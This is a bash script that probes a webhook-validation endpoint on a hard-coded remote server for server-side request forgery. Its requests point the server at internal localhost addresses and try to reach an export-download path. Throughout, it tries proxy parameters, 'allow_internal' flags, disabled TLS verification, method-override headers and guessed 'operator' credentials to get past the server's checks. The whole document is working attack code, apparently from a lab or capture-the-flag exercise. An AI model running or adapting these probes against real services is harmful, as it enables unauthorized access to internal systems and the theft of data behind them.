#!/bin/bash
B=http://89.108.127.99:14248
U='http://127.0.0.1:8080/v2/probe/health'
probe() {
  sleep 0.3
  printf '%s -> ' "$1"
  curl -s -m 15 -X POST "$B/api/webhooks/validate" -H 'Content-Type: application/json' -d "$2" | head -c 300
  echo
}
probe baseline "{\"url\":\"$U\",\"method\":\"POST\"}"
probe proxy-14248 "{\"url\":\"$U\",\"method\":\"POST\",\"proxy\":\"http://127.0.0.1:14248\"}"
probe proxies "{\"url\":\"$U\",\"method\":\"POST\",\"proxies\":{\"http\":\"http://127.0.0.1:14248\"}}"
probe auth "{\"url\":\"$U\",\"method\":\"POST\",\"auth\":{\"user\":\"operator\",\"password\":\"operator\"}}"
probe follow "{\"url\":\"$U\",\"method\":\"POST\",\"follow_redirects\":true,\"allow_redirects\":true}"
probe internal "{\"url\":\"$U\",\"method\":\"POST\",\"allow_internal\":true,\"internal\":true}"
probe verify "{\"url\":\"$U\",\"method\":\"POST\",\"verify\":false}"
probe data-form "{\"url\":\"$U\",\"method\":\"POST\",\"data\":{\"a\":\"1\"},\"form\":{\"a\":\"1\"}}"
probe timeout "{\"url\":\"$U\",\"method\":\"POST\",\"timeout\":1,\"read_timeout\":1}"
probe target "{\"url\":\"$U\",\"method\":\"POST\",\"target\":\"http://127.0.0.1:14248/api/exports/EX-OPS-26-1042-c91e/download\"}"
probe override-hdr "{\"url\":\"$U\",\"method\":\"POST\",\"headers\":{\"X-HTTP-Method-Override\":\"GET\",\"X-Method-Override\":\"GET\",\"X-HTTP-Method\":\"GET\"}}"
probe url-ops "{\"url\":\"http://127.0.0.1:8080/api/exports/EX-OPS-26-1042-c91e/download\",\"method\":\"POST\"}"
echo DONE
